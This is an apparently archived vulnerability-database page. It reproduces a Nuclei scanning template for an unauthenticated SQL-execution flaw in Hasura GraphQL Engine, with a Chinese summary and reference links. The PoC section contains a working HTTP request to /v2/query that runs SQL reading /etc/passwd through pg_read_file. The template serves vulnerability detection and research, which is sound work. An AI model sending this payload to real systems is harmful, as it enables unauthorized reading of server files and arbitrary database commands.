---
title: 'hasura-graphql-psql-exec: Hasura GraphQL Engine - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Hasura GraphQL Engine
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hasura-graphql-psql-exec.yaml
biupoc_url: https://poc.biu.life/ti/Q2yE_3eXguYmyJj27TFn_CT661yvGsYMNqprE5O2hU5UHbgeNAaofaThXco3JB4F-ox3Rh_jcAtuRLOaj_U4Os3UlUUGDRGknktVFo9YpvYlPckOGcHe
references:
- https://www.vulncheck.com/advisories/hasura-graphql-remote-code-execution
- https://nvd.nist.gov/vuln/detail/CVE-2021-47748
- https://www.exploit-db.com/exploits/49802
- https://github.com/advisories/GHSA-4v6h-qhxp-2wqw
- https://www.sentinelone.com/vulnerability-database/cve-2021-47748/
- https://github.com/projectdiscovery/nuclei-templates/issues/15275
---

# hasura-graphql-psql-exec: Hasura GraphQL Engine - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Q2yE_3eXguYmyJj27TFn_CT661yvGsYMNqprE5O2hU5UHbgeNAaofaThXco3JB4F-ox3Rh_jcAtuRLOaj_U4Os3UlUUGDRGknktVFo9YpvYlPckOGcHe) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Hasura GraphQL Engine
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Hasura GraphQL Engine allows remote unauthenticated users to execute arbitrary SQL statements via the '/v2/query' endpoint (aka remote code execution).

## PoC

```yaml
id: hasura-graphql-psql-exec

info:
  name: Hasura GraphQL Engine - Remote Code Execution
  author: Udyz
  severity: critical
  description: Hasura GraphQL Engine allows remote unauthenticated users to execute arbitrary SQL statements via the '/v2/query' endpoint (aka remote code execution).
  reference:
    - https://www.exploit-db.com/exploits/49802
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77
  metadata:
    max-request: 1
  tags: graphql,edb,hasura,rce,vuln

http:
  - raw:
      - |
        POST /v2/query HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {
          "type": "bulk",
          "source": "default",
          "args":[
            {
              "type": "run_sql",
              "args": {
                "source":"default",
                "sql":"SELECT pg_read_file('/etc/passwd',0,100000);",
                "cascade": false,
                "read_only": false
              }
            }
          ]
        }

    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"
        part: body
# digest: 4a0a00473045022100deae05e655c5e08760502be81ff786fe90a9fb70cd27b55466db8bf0bc6496dd0220326853ce11717277992c5f1fb327f1dc14751628ee507649df38c3f912d1a9e7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_hasura-graphql-psql-exec-hasura-graphql-engine-remote-code-execution.yaml`](../../pocs/2025/2025_hasura-graphql-psql-exec-hasura-graphql-engine-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hasura-graphql-psql-exec.yaml
- https://www.vulncheck.com/advisories/hasura-graphql-remote-code-execution
- https://nvd.nist.gov/vuln/detail/CVE-2021-47748
- https://www.exploit-db.com/exploits/49802
- https://github.com/advisories/GHSA-4v6h-qhxp-2wqw
- https://www.sentinelone.com/vulnerability-database/cve-2021-47748/
- https://github.com/projectdiscovery/nuclei-templates/issues/15275
